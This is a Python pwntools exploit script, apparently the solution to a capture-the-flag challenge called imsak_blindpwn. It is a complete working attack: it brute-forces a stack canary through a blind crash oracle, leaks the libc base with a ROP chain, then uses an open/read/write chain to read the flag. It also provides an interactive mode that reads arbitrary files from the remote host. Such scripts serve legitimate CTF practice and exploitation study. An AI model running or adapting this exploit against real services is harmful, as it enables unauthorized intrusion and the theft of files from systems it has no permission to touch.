#!/usr/bin/env python3
import re
import time
from pwn import *

if os.path.exists("./imsak_blindpwn"):
    bin_path = "./imsak_blindpwn"
elif os.path.exists("./dist/imsak_blindpwn"):
    bin_path = "./dist/imsak_blindpwn"
else:
    raise FileNotFoundError("imsak_blindpwn binary not found")

context.binary = elf = ELF(bin_path, checksec=False)
context.terminal = ["bash", "-lc"]
context.log_level = args.LOG_LEVEL or "warning"

HOST = args.HOST or "127.0.0.1"
PORT = int(args.PORT or 214)
ORACLE_TIMEOUT = float(args.ORACLE_TIMEOUT or 0.20)
OFFSET = 0x88
FLAG_PATH = args.FLAG_PATH or "/home/ctf/flag.txt"
MODE = (args.MODE or "flag").lower()
READ_SIZE = int(args.READ_SIZE or "0x400", 0)

if os.path.exists("./libc.so.6"):
    libc = ELF("./libc.so.6", checksec=False)
elif os.path.exists("./dist/libc.so.6"):
    libc = ELF("./dist/libc.so.6", checksec=False)
else:
    libc = ELF("/lib/x86_64-linux-gnu/libc.so.6", checksec=False)

pop_rdi = elf.symbols["gadget_pop_rdi"]
pop_rsi = elf.symbols["gadget_pop_rsi"]
pop_rdx = elf.symbols["gadget_pop_rdx"]
ret = ROP(elf).find_gadget(["ret"]).address


def connect():
    return remote(HOST, PORT)


def oracle(payload):
    io = connect()
    io.send(payload)
    io.shutdown("send")
    ok = False
    try:
        data = io.recv(timeout=ORACLE_TIMEOUT)
        ok = data is not None and b"OK\n" in data
    except EOFError:
        ok = False
    finally:
        io.close()
    return ok


def brute_canary():
    canary = b"\x00"
    for idx in range(1, 8):
        found = False
        for guess in range(0x100):
            payload = b"A" * OFFSET + canary + p8(guess)
            if oracle(payload):
                canary += p8(guess)
                print(f"[+] canary[{idx}] = 0x{guess:02x}")
                found = True
                break
        if not found:
            raise RuntimeError(f"failed to recover canary byte {idx}")
    return canary


def leak_libc_base(canary):
    chain = flat(
        pop_rdi,
        1,
        pop_rsi,
        elf.got["write"],
        pop_rdx,
        8,
        elf.plt["write"],
    )
    payload = b"A" * OFFSET + canary + b"B" * 8 + chain

    io = connect()
    io.send(payload)
    leak = io.recvn(8, timeout=1.0)
    io.close()

    if len(leak) != 8:
        raise RuntimeError("failed to leak write@GLIBC")

    write_leak = u64(leak)
    libc_base = write_leak - libc.symbols["write"]
    print(f"[+] write@libc = {hex(write_leak)}")
    print(f"[+] libc base  = {hex(libc_base)}")
    return libc_base


def read_remote_file(canary, libc_base, path, out_size=READ_SIZE):
    libc.address = libc_base
    if out_size <= 0 or out_size > 0x1000:
        raise ValueError("READ_SIZE must be between 1 and 0x1000")

    # Use libc .bss as scratch space because binary .bss is tiny.
    scratch = libc.bss(0x7000)
    path_addr = scratch
    out_addr = scratch + 0x200
    path_bytes = path.encode() + b"\x00"
    if len(path_bytes) > 0x100:
        raise ValueError("path too long (max 0xff chars)")

    chain = flat(
        pop_rdi,
        0,
        pop_rsi,
        path_addr,
        pop_rdx,
        0x100,
        elf.plt["read"],
        pop_rdi,
        path_addr,
        pop_rsi,
        0,
        ret,
        libc.symbols["open"],
        pop_rdi,
        3,
        pop_rsi,
        out_addr,
        pop_rdx,
        out_size,
        elf.plt["read"],
        pop_rdi,
        1,
        pop_rsi,
        out_addr,
        pop_rdx,
        out_size,
        elf.plt["write"],
    )
    payload = b"A" * OFFSET + canary + b"C" * 8 + chain

    io = connect()
    io.send(payload)
    time.sleep(0.03)
    io.send(path_bytes)
    io.shutdown("send")
    data = io.recvrepeat(1.0)
    io.close()
    return data.rstrip(b"\x00")


def grab_flag(canary, libc_base):
    data = read_remote_file(canary, libc_base, FLAG_PATH, out_size=0x200)

    m = re.search(rb"RAMADHANCTF\{[^}]+\}", data)
    if not m:
        print("[-] flag not found in output")
        print(f"[*] raw output: {data!r}")
        return None

    flag = m.group(0).decode()
    print(f"[+] FLAG: {flag}")
    return flag


def shell_mode(canary, libc_base):
    print("[+] ORW shell ready")
    print("[*] commands: flag | cat <path> | quit")
    while True:
        try:
            cmd = input("orw$ ").strip()
        except EOFError:
            print()
            return

        if not cmd:
            continue
        if cmd in ("quit", "exit", "q"):
            return
        if cmd in ("help", "?"):
            print("flag | cat <path> | quit")
            continue

        if cmd == "flag":
            target = FLAG_PATH
        elif cmd.startswith("cat "):
            target = cmd[4:].strip()
            if not target:
                print("[-] usage: cat <path>")
                continue
        else:
            print("[-] unknown command, use: flag | cat <path> | quit")
            continue

        try:
            data = read_remote_file(canary, libc_base, target, out_size=READ_SIZE)
        except ValueError as exc:
            print(f"[-] {exc}")
            continue

        if not data:
            print("[-] empty output (file not found / permission denied / binary null data)")
            continue

        try:
            print(data.decode("utf-8", errors="replace"), end="" if data.endswith(b"\n") else "\n")
        except Exception:
            print(repr(data))


def main():
    if args.CANARY:
        canary_int = int(args.CANARY, 16)
        canary = p64(canary_int)
        print(f"[*] using provided canary: {hex(canary_int)}")
    else:
        print("[*] bruteforcing canary via blind oracle ...")
        canary = brute_canary()

    libc_base = leak_libc_base(canary)
    if MODE in ("leak", "stage1"):
        print("[+] mode leak selesai")
        return

    if MODE in ("shell", "interactive"):
        shell_mode(canary, libc_base)
        return

    if MODE in ("flag", "orw"):
        flag = grab_flag(canary, libc_base)
        if flag is None:
            raise SystemExit(1)
        return

    raise SystemExit(f"unknown MODE={MODE}. use MODE=flag|shell|leak")


if __name__ == "__main__":
    main()
